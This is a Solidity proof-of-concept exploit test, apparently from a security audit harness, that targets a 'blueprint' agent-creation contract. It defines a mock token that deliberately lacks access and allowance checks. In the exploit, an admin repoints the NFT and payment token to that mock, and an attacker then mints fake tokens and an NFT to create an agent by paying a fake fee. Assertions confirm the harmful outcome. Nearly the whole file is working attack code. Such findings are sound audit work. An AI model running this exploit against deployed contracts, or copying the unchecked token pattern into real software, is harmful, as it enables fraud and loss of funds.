// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract DualToken_9011_L11_r1 {
    mapping(uint256 => address) private _owners;
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;

    function mintNFT(address to, uint256 tokenId) external { _owners[tokenId] = to; }
    function mint(address to, uint256 amount) external { _balances[to] += amount; }

    function ownerOf(uint256 tokenId) external view returns (address) { return _owners[tokenId]; }
    function balanceOf(address owner) external view returns (uint256) { return _balances[owner]; }
    function allowance(address owner, address spender) external view returns (uint256) { return _allowances[owner][spender]; }
    function approve(address spender, uint256 amount) external returns (bool) {
        _allowances[msg.sender][spender] = amount;
        return true;
    }
    function transfer(address to, uint256 amount) external returns (bool) {
        _balances[msg.sender] -= amount;
        _balances[to] += amount;
        return true;
    }
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        _balances[from] -= amount;
        _balances[to] += amount;
        return true;
    }
    function totalSupply() external view returns (uint256) { return 0; }
}

contract Exploit_9011_L11_r1 is ExhibitHarness {
    DualToken_9011_L11_r1 dual;
    address attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        dual = new DualToken_9011_L11_r1();

        // Admin (owner) repoints NFT contract and registers the same contract as a payment token.
        blueprint.setNFTContractAddress(address(dual));
        blueprint.addPaymentAddress(address(dual));
        blueprint.setCreateAgentTokenCost(address(dual), 100e18);

        _attacker(attacker);
        _measureToken(address(dual));

        // Attacker mints fake tokens/NFT and approves the blueprint.
        vm.startPrank(attacker);
        dual.mint(attacker, 1000e18);
        dual.mintNFT(attacker, 1);
        dual.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("attackerProject");
        bytes32 reqId = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server",
            address(dual)
        );
        vm.stopPrank();

        // Harmful outcome: agent created and fake "fee" moved to fee collection.
        (BlueprintCore.Status status, ) = blueprint.requestDeploymentStatus(reqId);
        assertTrue(status != BlueprintCore.Status.Init, "agent not created");
        assertEq(
            dual.balanceOf(blueprint.feeCollectionWalletAddress()),
            100e18,
            "fake fee not paid"
        );
    }
}
